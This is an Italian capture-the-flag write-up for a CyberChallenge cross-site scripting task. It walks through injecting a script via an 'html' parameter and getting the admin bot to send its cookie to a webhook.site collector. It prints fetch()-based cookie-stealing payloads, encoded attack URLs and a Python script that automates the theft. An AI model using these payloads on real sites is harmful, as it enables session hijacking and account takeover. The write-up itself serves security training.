# Cross-Site Scripting

## XSS1

Ottenere il cookie dell'amministratore dal sito http://xss1.challs.cyberchallenge.it/. In JavaScript si può accedere al cookie con ```document.cookie```, in seguito si può inviare a sé stessi utilizzando un pingback all'indirizzo di https://webhook.site/. 


Dal sito si può notare come il pulsante in alto a sinistra ha utilizza una variabile ```url```, assegnata in base al contenuto della casella testuale accanto. 
Il pulsante centrale invece utilizza una variabile ```html``` inizializzata dal testo accanto al pulsante. 

Inserendo del testo direttamente nelle caselle testuali questo viene passato per una funzione di escaping dei caratteri HTML, ma si può comunque modificare l'URL inserendo direttamente il valore della variabile. 

Per accedere al cookie corrente si usa ```document.cookie```, utilizzando il parametro ```html```. Per accedere ad un URL, su JavaScript si può utilizzare la funzione ```fetch()```, quindi per effettuare un pingback si può inserire nella variabile ```html``` uno script JavaScript che usa questa funzione:
```html
<script>fetch("https://webhook.site/<your-webhook>");</script>
```
Tuttavia questo viene inviato dal proprio browser, e senza aver effettuato un login è vuoto, bisogna farlo inviare dal server. Per effettuare questo, si prende l'URL risultante, e si passa come parametro di ```url```, in questo modo è il server, che contiene la flag, a mandare la richiesta:
```
http://xss1.challs.cyberchallenge.it/?html=%3Cscript%3Efetch%28%22https%3A%2F%2Fwebhook.site%2F%3Cyour-webhook%3E%22%29%3B%3C%2Fscript%3E
```

Ora bisogna passare il cookie contenente la flag. Ci si accede con ```document.cookie```, il codice diventa:
```html
<script>fetch("https://webhook.site/<your-webhook>?cookie"+document.cookie);</script>
```
Si passa allora l'URL risultante alla variabile ```url```:
```
http://xss1.challs.cyberchallenge.it/?html=%3Cscript%3Efetch%28%22https%3A%2F%2Fwebhook.site%2F%3Cyour-webhook%3E%3Fcookie%22%2Bdocument.cookie%29%3B%3C%2Fscript%3E
```
In questo modo da https://webhook.site, si può leggere la flag inviata. 

Per automatizzare questo processo, è necessario usare delle funzioni di escaping HTML, nel formato ```%xx```:
```py
import requests, urllib.parse, json

URL = "http://xss1.challs.cyberchallenge.it/"
WEBHOOK_URL = "https://webhook.site/"

# check your token at https://webhook.site
# 00000000-0000-0000-0000-000000000000
webhook_token   = "00000000-0000-0000-0000-000000000000"
webhook_api_key = "00000000-0000-0000-0000-000000000000"


payload_html = f"<script>fetch(\"{WEBHOOK_URL}{webhook_token}?cookie=\"+document.cookie);</script>"
payload_url = {
    "url" : URL+"?html="+urllib.parse.quote(payload_html, safe='/', encoding=None, errors=None)
}
requests.get(URL+"report", params=payload_url)

headers = {
    "Accept" : "application/json",
    "content-type" : "application/json",
    "Api-Key" : webhook_api_key
}

r = requests.get(f"{WEBHOOK_URL}token/{webhook_token}/request/latest/raw", headers=headers)

print(json.loads(r.text)["data"][0]["query"]["cookie"])

```